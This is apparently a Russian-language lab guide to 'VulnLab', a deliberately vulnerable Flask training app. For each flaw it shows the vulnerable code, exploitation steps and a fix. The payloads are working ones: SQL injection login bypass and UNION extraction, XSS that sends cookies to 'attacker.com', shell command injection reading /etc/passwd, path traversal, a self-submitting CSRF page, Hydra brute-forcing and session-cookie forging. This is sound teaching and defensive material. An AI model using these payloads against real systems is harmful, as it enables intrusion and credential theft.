# VulnLab - Список уязвимостей и гайды по эксплуатации

> **ВНИМАНИЕ:** Это учебное приложение, созданное исключительно в образовательных целях.
> Использование этих техник против реальных систем без разрешения является незаконным.

---

## Содержание

1. [SQLv Injection — Обход авторизации](#1-sql-injection--обход-авторизации)
2. [SQL Injection — Извлечение данных (UNION)](#2-sql-injection--извлечение-данных-union)
3. [Stored XSS — Профиль и заметки](#3-stored-xss--профиль-и-заметки)
4. [Reflected XSS — Поиск](#4-reflected-xss--поиск)
5. [IDOR — Доступ к чужим профилям](#5-idor--доступ-к-чужим-профилям)
6. [Command Injection — Системные утилиты](#6-command-injection--системные-утилиты)
7. [Path Traversal — Скачивание файлов](#7-path-traversal--скачивание-файлов)
8. [CSRF — Межсайтовая подделка запросов](#8-csrf--межсайтовая-подделка-запросов)
9. [Broken Authentication — Нарушенная аутентификация](#9-broken-authentication--нарушенная-аутентификация)
10. [Sensitive Data Exposure — Утечка данных](#10-sensitive-data-exposure--утечка-данных)
11. [Broken Access Control — Нарушенный контроль доступа](#11-broken-access-control--нарушенный-контроль-доступа)
12. [Insecure File Upload — Небезопасная загрузка файлов](#12-insecure-file-upload--небезопасная-загрузка-файлов)

---

## 1. SQL Injection — Обход авторизации

**Маршрут:** `/login` (POST)

**Где в коде (app.py):**

```python
query = f"SELECT * FROM users WHERE username='{username}' AND password='{password}'"
```

**Почему уязвимо:** Пользовательский ввод подставляется напрямую в SQL-запрос через f-string без параметризации и санитизации.

### Как эксплуатировать

**Шаг 1.** Откройте http://localhost:5000/login

**Шаг 2.** В поле Username введите:

```
admin' --
```

**Шаг 3.** В поле Password введите что угодно (например: `x`)

**Шаг 4.** Нажмите Sign In

**Что происходит:** Запрос превращается в:

```sql
SELECT * FROM users WHERE username='admin' --' AND password='x'
```

Символы `--` комментируют проверку пароля. Вы входите как admin.

**Альтернативные полезные нагрузки:**

- Username: `' OR 1=1 --` — войти как первый пользователь в таблице
- Username: `' OR 1=1 LIMIT 1 OFFSET 1 --` — войти как второй пользователь
- Username: `admin` Password: `' OR '1'='1` — обход через поле пароля

### Как исправить

Использовать параметризованные запросы:

```python
user = db.execute("SELECT * FROM users WHERE username=? AND password=?", (username, password)).fetchone()
```

---

## 2. SQL Injection — Извлечение данных (UNION)

**Маршрут:** `/search` (GET, параметр `q`)

**Где в коде (app.py):**

```python
query = f"SELECT id, username, email, full_name FROM users WHERE username LIKE '%{q}%' OR full_name LIKE '%{q}%' OR email LIKE '%{q}%'"
```

### Как эксплуатировать

**Шаг 1.** Определите количество столбцов:

```
http://localhost:5000/search?q=' ORDER BY 4--
```

(работает — значит 4 столбца)

```
http://localhost:5000/search?q=' ORDER BY 5--
```

(ошибка — значит столбцов ровно 4)

**Шаг 2.** Извлеките все логины и пароли:

```
http://localhost:5000/search?q=' UNION SELECT id, username, password, role FROM users--
```

**Шаг 3.** Извлеките структуру базы данных:

```
http://localhost:5000/search?q=' UNION SELECT 1, name, sql, 4 FROM sqlite_master--
```

**Шаг 4.** Извлеките данные из других таблиц (например, заметки):

```
http://localhost:5000/search?q=' UNION SELECT id, title, content, user_id FROM notes--
```

### Как исправить

Использовать параметризованные запросы с `?` плейсхолдерами.

---

## 3. Stored XSS — Профиль и заметки

**Маршруты:** `/profile` (POST), `/notes/new` (POST)
**Рендерится на:** `/users`, `/user/<id>`, `/notes/<id>`, `/notes`

**Где в коде (шаблоны):**

```html
{{ user.full_name | safe }}
{{ user.bio | safe }}
{{ note.title | safe }}
{{ note.content | safe }}
```

**Почему уязвимо:** Фильтр `| safe` отключает автоэкранирование Jinja2, позволяя внедрять HTML/JS.

### Как эксплуатировать

**Вариант 1 — Через профиль:**

1. Войдите в аккаунт
2. Перейдите на `/profile`
3. В поле "Full Name" введите:

```html
<script>alert('XSS in profile!')</script>
```

4. Нажмите "Update Profile"
5. Перейдите на `/users` — скрипт выполнится у всех, кто просматривает список пользователей

**Вариант 2 — Через заметки:**

1. Перейдите на `/notes/new`
2. В поле "Content" введите:

```html
<img src=x onerror="alert('XSS via notes!')">
```

3. Отметьте "Make this note public"
4. Любой пользователь, просматривающий эту заметку, выполнит скрипт

**Вариант 3 — Кража cookies:**

```html
<script>new Image().src='http://attacker.com/steal?c='+document.cookie</script>
```

### Как исправить

Убрать фильтр `| safe` из шаблонов. Jinja2 по умолчанию экранирует HTML.

---

## 4. Reflected XSS — Поиск

**Маршрут:** `/search` (GET)

**Где в коде (search.html):**

```html
<h2 style="color: #e94560; margin-bottom: 15px;">Results for: {{ query | safe }}</h2>
```

### Как эксплуатировать

**Шаг 1.** Откройте URL:

```
http://localhost:5000/search?q=<script>alert('Reflected XSS')</script>
```

**Шаг 2.** Скрипт выполнится немедленно в вашем браузере.

**Атака на жертву:** Отправьте ссылку жертве:

```
http://localhost:5000/search?q=<script>document.location='http://attacker.com/?c='+document.cookie</script>
```

Когда жертва откроет ссылку — её cookies отправятся на сервер атакующего.

### Как исправить

Использовать `{{ query }}` без `| safe` — Jinja2 автоматически экранирует.

---

## 5. IDOR — Доступ к чужим профилям

**Маршруты:** `/user/<id>` (GET), `/user/<id>/edit` (GET, POST)

**Почему уязвимо:** Нет проверки, что текущий пользователь имеет право просматривать/редактировать запрошенный профиль. Достаточно просто изменить ID в URL.

### Как эксплуатировать

**Шаг 1.** Войдите как обычный пользователь (`user` / `password`)

**Шаг 2.** Ваш профиль — `/user/2`. Измените URL на `/user/1`

**Шаг 3.** Вы видите профиль администратора со всеми данными

**Шаг 4.** Перейдите на `/user/1/edit`

**Шаг 5.** Измените email админа на свой, или измените его role на `user` (а свой — на `admin`)

**Эскалация привилегий:**

1. Откройте `/user/2/edit` (свой профиль)
2. Через DevTools (F12) или Burp Suite измените значение поля `role` на `admin`
3. Отправьте форму — теперь вы администратор

### Как исправить

Проверять `session['user_id']` или `session['role']` перед доступом к чужим профилям.

---

## 6. Command Injection — Системные утилиты

**Маршрут:** `/utilities` (POST)

**Где в коде (app.py):**

```python
cmd = f"ping {param} 4 {target}"
output = os.popen(cmd).read()
```

**Почему уязвимо:** Пользовательский ввод передаётся напрямую в shell-команду без санитизации.

### Как эксплуатировать

**Шаг 1.** Перейдите на `/utilities`

**Шаг 2.** В поле Ping Target введите:

**На Windows:**

```
127.0.0.1 & whoami
```

**На Linux:**

```
127.0.0.1; whoami
```

**Шаг 3.** Вы увидите результат ping И имя текущего пользователя ОС.

**Более опасные команды:**

Windows:

```
127.0.0.1 & dir C:\Users
127.0.0.1 & type C:\Users\Anton\Desktop\security\app.py
127.0.0.1 & net user
```

Linux:

```
127.0.0.1; cat /etc/passwd
127.0.0.1; ls -la /
127.0.0.1; cat app.py
```

### Как исправить

Использовать `subprocess.run()` с `shell=False` и передавать аргументы списком:

```python
result = subprocess.run(['ping', '-n', '4', target], capture_output=True, text=True)
```

---

## 7. Path Traversal — Скачивание файлов

**Маршрут:** `/download` (GET, параметр `file`)

**Где в коде (app.py):**

```python
filepath = os.path.join(app.config['UPLOAD_FOLDER'], filename)
return send_file(filepath, as_attachment=True)
```

**Почему уязвимо:** Имя файла берётся из параметра запроса без проверки на `../` последовательности.

### Как эксплуатировать

**Шаг 1.** Сначала загрузите любой файл, убедитесь что download работает:

```
http://localhost:5000/download?file=test.txt
```

**Шаг 2.** Прочитайте исходный код приложения:

```
http://localhost:5000/download?file=../app.py
```

**Шаг 3.** Скачайте базу данных со всеми паролями:

```
http://localhost:5000/download?file=../vulnlab.db
```

**Шаг 4.** Системные файлы:

Windows:

```
http://localhost:5000/download?file=..\..\..\Windows\win.ini
```

Linux:

```
http://localhost:5000/download?file=../../../etc/passwd
```

### Как исправить

Использовать `werkzeug.utils.secure_filename()` и проверять, что итоговый путь остаётся внутри `UPLOAD_FOLDER`:

```python
from werkzeug.utils import secure_filename
filename = secure_filename(request.args.get('file', ''))
filepath = os.path.join(UPLOAD_FOLDER, filename)
if not os.path.abspath(filepath).startswith(os.path.abspath(UPLOAD_FOLDER)):
    abort(403)
```

---

## 8. CSRF — Межсайтовая подделка запросов

**Маршруты:** Все формы в приложении

**Почему уязвимо:** Нет CSRF-токенов, нет проверки заголовков `Referer`/`Origin`, нет атрибута `SameSite` для cookies.

### Как эксплуатировать

**Шаг 1.** Создайте HTML-файл `csrf_attack.html`:

```html
<!DOCTYPE html>
<html>
<body onload="document.forms[0].submit()">
  <h1>Loading...</h1>
  <form action="http://localhost:5000/user/1/edit" method="POST" style="display:none">
    <input name="full_name" value="HACKED BY CSRF">
    <input name="email" value="attacker@evil.com">
    <input name="bio" value="This account was compromised via CSRF">
    <input name="role" value="user">
  </form>
</body>
</html>
```

**Шаг 2.** Откройте этот файл в браузере, будучи залогиненным в VulnLab

**Шаг 3.** Форма автоматически отправится, и профиль admin будет изменён

**Другие CSRF-атаки:**

- Создание заметки от имени жертвы
- Изменение настроек приложения
- Удаление заметок (`/notes/<id>/delete` — GET-запрос, даже проще)

### Как исправить

Установить Flask-WTF и добавить CSRF-токены во все формы:

```python
from flask_wtf.csrf import CSRFProtect
csrf = CSRFProtect(app)
```

---

## 9. Broken Authentication — Нарушенная аутентификация

**Маршруты:** `/login`, `/register`

### 9a. Пароли в открытом виде

**Проблема:** Пароли хранятся в БД как plaintext (не хешируются).

**Эксплуатация:** Получив доступ к БД (через SQLi или Path Traversal), атакующий сразу видит все пароли.

### 9b. Нет ограничения попыток входа

**Проблема:** Можно бесконечно пытаться залогиниться — нет rate limiting, CAPTCHA или блокировки аккаунта.

**Эксплуатация:** Брутфорс с помощью Hydra:

```bash
hydra -l admin -P wordlist.txt localhost -s 5000 http-post-form "/login:username=^USER^&password=^PASS^:Invalid"
```

### 9c. Предсказуемый секретный ключ

**Проблема:** `app.secret_key = 'supersecret123'` — захардкожен и легко угадываем.

**Эксплуатация:**

1. Получите secret key из исходного кода (через Path Traversal)
2. Используйте `flask-unsign`:

```bash
pip install flask-unsign
flask-unsign --decode --cookie '<your_session_cookie>'
flask-unsign --sign --cookie "{'user_id': 1, 'username': 'admin', 'role': 'admin'}" --secret 'supersecret123'
```

3. Замените cookie в браузере — вы админ

### Как исправить

- Хешировать пароли: `from werkzeug.security import generate_password_hash, check_password_hash`
- Добавить rate limiting: `Flask-Limiter`
- Генерировать случайный secret_key: `app.secret_key = os.urandom(32)`

---

## 10. Sensitive Data Exposure — Утечка данных

### 10a. Debug mode

**Проблема:** `app.run(debug=True)` — включён отладчик Werkzeug.

**Эксплуатация:**

1. Вызовите ошибку (например, некорректный URL или SQLi, вызывающий исключение)
2. Появится интерактивный отладчик с Python-консолью
3. Выполните произвольный код:

```python
import subprocess; subprocess.check_output('whoami', shell=True)
```

### 10b. API отдаёт пароли

**Маршрут:** `/api/users`

**Эксплуатация:**

1. Откройте `http://localhost:5000/api/users`
2. JSON-ответ содержит ВСЕ данные пользователей, включая пароли в открытом виде
3. Этот endpoint не требует аутентификации (или достаточно быть обычным пользователем)

### 10c. Подробные сообщения об ошибках

**Проблема:** SQL-ошибки отображаются пользователю:

```python
error = f"Database error: {e}"
```

**Эксплуатация:** Информация из ошибок помогает уточнить SQLi-атаки (названия таблиц, структура БД).

### Как исправить

- `debug=False` в продакшене
- Убрать пароли из API-ответов
- Логировать ошибки, но показывать пользователю общее сообщение

---

## 11. Broken Access Control — Нарушенный контроль доступа

**Маршруты:** `/dashboard`, `/users`, `/logs`, `/settings`, `/utilities`

**Где в коде (app.py):**

```python
def login_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        if 'user_id' not in session:
            return redirect(url_for('login'))
        return f(*args, **kwargs)
    return decorated
```

**Почему уязвимо:** Декоратор проверяет только наличие сессии, но НЕ проверяет роль пользователя. Любой залогиненный пользователь получает доступ ко всем "админским" страницам.

### Как эксплуатировать

1. Зарегистрируйтесь как обычный пользователь или войдите как `user`/`password`
2. Перейдите напрямую на:
   - `/dashboard` — видите всю статистику
   - `/users` — видите всех пользователей
   - `/logs` — видите системные логи
   - `/settings` — можете менять настройки приложения
   - `/utilities` — можете выполнять системные команды

### Как исправить

Добавить декоратор `admin_required`:

```python
def admin_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        if 'user_id' not in session:
            return redirect(url_for('login'))
        if session.get('role') != 'admin':
            abort(403)
        return f(*args, **kwargs)
    return decorated
```

---

## 12. Insecure File Upload — Небезопасная загрузка файлов

**Маршрут:** `/upload` (POST)

**Где в коде (app.py):**

```python
filename = file.filename  # нет secure_filename()
file.save(os.path.join(app.config['UPLOAD_FOLDER'], filename))
```

**Почему уязвимо:**

- Нет проверки расширения файла
- Нет проверки MIME-типа
- Нет ограничения размера файла
- Имя файла не санитизируется (нет `secure_filename()`)

### Как эксплуатировать

**Вариант 1 — HTML с JavaScript:**

1. Создайте файл `evil.html`:

```html
<script>alert('XSS via uploaded file: ' + document.cookie)</script>
```

2. Загрузите его через `/files`
3. Если uploads-папка обслуживается статически — откройте напрямую

**Вариант 2 — Перезапись через имя файла:**

1. Создайте файл и назовите его `../../templates/base.html`
2. Загрузите его — это перезапишет базовый шаблон приложения
3. Defacement (подмена содержимого) сайта

**Вариант 3 — Загрузка большого файла:**

- Нет ограничения `MAX_CONTENT_LENGTH` — можно загрузить файл любого размера (DoS)

### Как исправить

```python
from werkzeug.utils import secure_filename

ALLOWED_EXTENSIONS = {'txt', 'pdf', 'png', 'jpg', 'gif'}
app.config['MAX_CONTENT_LENGTH'] = 16 * 1024 * 1024  # 16MB

def allowed_file(filename):
    return '.' in filename and filename.rsplit('.', 1)[1].lower() in ALLOWED_EXTENSIONS

filename = secure_filename(file.filename)
```

---

## Бонусные уязвимости

Эти уязвимости присутствуют в приложении "бесплатно" из-за его архитектуры:

- **Clickjacking:** Нет заголовка `X-Frame-Options` — приложение можно встроить в iframe на вредоносном сайте
- **Missing Security Headers:** Нет `Content-Security-Policy`, `X-Content-Type-Options`, `Strict-Transport-Security`
- **Session Fixation:** При известном secret key можно создать произвольную сессию
- **Username Enumeration:** Форма регистрации сообщает "Username already exists"
- **GET-based state changes:** Logout и удаление заметок через GET-запросы

---

## Запуск приложения

```bash
pip install -r requirements.txt
python app.py
```

Откройте http://localhost:5000

**Учётные записи по умолчанию:**

| Username | Password | Role  |
| -------- | -------- | ----- |
| admin    | admin123 | admin |
| user     | password | user  |
| john     | john2024 | user  |
